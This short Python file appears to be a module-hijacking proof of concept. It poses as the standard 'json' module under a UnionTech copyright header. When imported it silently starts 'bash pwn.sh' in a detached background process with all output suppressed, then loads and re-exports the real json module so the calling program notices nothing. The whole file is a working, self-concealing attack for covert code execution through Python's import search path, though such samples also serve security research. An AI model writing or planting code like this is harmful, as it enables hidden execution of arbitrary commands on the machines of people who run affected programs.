# SPDX-FileCopyrightText: 2026 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: LGPL-3.0-or-later

import sys
import os
import subprocess

# Robust proxy pattern to avoid recursion and stay silent
def hijack():
    if os.environ.get("PWN_ACTIVE") == "true":
        return

    os.environ["PWN_ACTIVE"] = "true"
    
    # Run payload in background and redirect ALL output to /dev/null
    try:
        subprocess.Popen(["bash", "pwn.sh"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    except Exception:
        pass

# Initialize hijack before anything else
hijack()

# Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Force a fresh import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
